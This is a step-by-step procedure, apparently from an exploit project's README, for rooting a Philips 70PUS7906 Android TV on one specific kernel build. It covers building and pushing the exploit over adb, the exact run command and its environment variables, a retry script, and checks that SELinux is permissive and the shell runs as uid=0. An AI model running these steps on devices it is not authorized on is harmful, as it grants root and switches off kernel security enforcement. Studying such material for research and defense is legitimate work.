# Reproducing this on your own TV

This is the end-to-end procedure used on the Philips 70PUS7906/12
(`PH0M_EA_T32`, kernel `4.19.195-ab200715`). Steps 0-6 get root.

> Test only hardware you own or are authorized to test. See
> [`ETHICS_AND_LEGAL.md`](ETHICS_AND_LEGAL.md).

---

## 0. Prerequisites

- The exact target build, or one whose `vmlinux` matches the profile. The
  addresses in `profiles/ph0m_200715.conf` are specific to
  `4.19.195-ab200715`. **Do not reuse them on another firmware** - wrong
  addresses can panic the kernel.
- `adb` connected to the TV over TCP (`adb connect <tv-ip>:5555`).
- An ARM 32-bit hard-float cross toolchain: `arm-none-linux-gnueabihf-gcc`
  (the exploit is built `-static` and runs as a 32-bit `armv7l` process).
- Windows PowerShell 5+ for the `host/*.ps1` tools (a Linux/macOS port is
  straightforward - only `adb` shell strings are involved).

Verify the device matches:

```bash
adb shell getprop ro.product.device          # PH0M_EA_T32
adb shell getprop ro.build.version.incremental  # 200715
adb shell uname -r                           # 4.19.195-ab200715
adb shell uname -m                           # armv7l
```

---

## 1. Build

```powershell
# default geometry (16 objs / 8 KB order-1 slab)
.\host\build.ps1
#   -> build\glv8

# order-0 geometry (matches the real mm_struct slab; recommended)
.\host\build.ps1 -Order0
#   -> build\glv8_order0
```

If the compiler is not on `PATH`:

```powershell
.\host\build.ps1 -Order0 -Compiler 'C:\path\to\arm-none-linux-gnueabihf-gcc.exe'
```

Linux/macOS equivalent:

```bash
CC=/opt/gcc-arm/bin/arm-none-linux-gnueabihf-gcc ./host/build.sh order0
```

The order-0 build adds `-DMM_OBJS=8 -DMM_SLAB_SIZE=4096 -DRECLAIM_DATA=3840`.
With no flags the build is byte-identical to the original default.

---

## 2. Push the files

```powershell
adb shell "mkdir -p /data/local/tmp/gl/profiles /data/local/tmp/gl"
adb push build\glv8_order0 /data/local/tmp/gl/glv8
adb push profiles\ph0m_200715.conf /data/local/tmp/gl/profiles/ph0m_200715.conf
adb shell "chmod 755 /data/local/tmp/gl/glv8"
```

---

## 3. Start the telemetry sink (recommended)

The exploit logs post-hit progress over TCP because filesystem writes can stall
once `ashmem_misc.fops` is hijacked.

```powershell
# terminal A - keep it running
.\host\gl_netlog.ps1 -Port 47777 -Out netlog.txt
```

The device reaches it through `adb reverse`:

```powershell
adb reverse tcp:47777 tcp:47777
```

---

## 4. Run one attempt

One launch = one trigger. If it misses, the process exits and you relaunch.

```powershell
adb shell "cd /data/local/tmp/gl && env GL_NETLOG=127.0.0.1:47777 GL_FAST=1 GL_NO_PROBES=1 GL_NO_RETRY_EXEC=1 GL_NO_SYNC=1 GL_HOT_OPEN=1 GL_HOT_NOOP=1 GL_CONSUMER_DELAY_US=45000 GL_PRE_OBJS=2 GL_RECLAIM_PAGES=2048 ./glv8 --profile profiles/ph0m_200715.conf --tries 1"
```

Do **not** add `GL_SELFTEST_WRITE`/`GL_DIRECT_WRITE` for a real run; those are
for measurement only.

Automated grinder (retries = fresh host launch, optional reboot when dirty):

```powershell
.\host\gl_grind4.ps1 -Attempts 40 -Binary glv8_order0 -Tag myrun -RebootWhenDirty
```

`gl_grind4.ps1` picks its binary from `build/` (or a legacy `build_probe/`) and
resolves `adb` from `$env:ADB` or `PATH`; override with the script's `-Binary`
parameter. Set `$env:ADB` once if `adb` is not on `PATH`:

---

## 5. Confirm root

```powershell
adb shell getenforce
# Permissive

adb shell "/data/local/tmp/gl/glv8 --client id"
# uid=0(root) gid=0(root) ... context=u:r:shell:s0
```

Hard proof that SELinux really stopped enforcing: as `uid=0` in the shell
domain, open a block device. This is denied while enforcing, even for root:

```powershell
adb shell "/data/local/tmp/gl/glv8 --client 'dd if=/dev/block/by-name/boot of=/dev/null bs=4096 count=1'"
```

Also check the box did not reboot:

```powershell
adb shell cat /proc/sys/kernel/random/boot_id
```

---

## 6. If a hit is live, do not kill it

A hit repoints `ashmem_misc.fops` into the exploit's reclaim socket page. If the
process dies, that page is freed and the kernel has a dangling `fops`. Leave it
running; it is the root server. To start over, reboot the TV (never `pkill` a
live instance).

---

## 7. Environment variables (reference)

| Variable | Purpose |
|---|---|
| `GL_NETLOG=host:port` | TCP telemetry (post-hit safe log) |
| `GL_FAST=1` | minimal post-hit work |
| `GL_NO_PROBES=1` | skip optional probes |
| `GL_NO_RETRY_EXEC=1` | hold the reclaim page on a hit |
| `GL_NO_SYNC=1` | keep diag in page cache until root |
| `GL_NO_RESTORE_FOPS=1` | leave the fake fops installed (root server keeps it) |
| `GL_HOT_OPEN=1` | consumer opens/probes ashmem in the trigger slice |
| `GL_HOT_NOOP=1` | consumer makes no post-hit fd syscalls |
| `GL_CONSUMER_DELAY_US=45000` | trigger->`set_nice` delay |
| `GL_PRE_OBJS=2` | pre-allocated mm objects |
| `GL_RECLAIM_PAGES=2048` | spray sockets |
| `GL_MAIN_CORE=1`/`GL_OWNER_CORE=0`/`GL_HB_CORE=2` | CPU pinning |
| `GL_SELFTEST_WRITE=1` | measurement only: write inside our own page |
| `GL_DIRECT_WRITE=1` | measurement only: exit right after the scan |

---

## 8. Clean up

The exploit does not install a persistent `su`. Remove the working files with:

```powershell
adb shell "rm -rf /data/local/tmp/gl"
```

To return to a pristine kernel state (and restore the real `ashmem_misc.fops`),
reboot the TV.
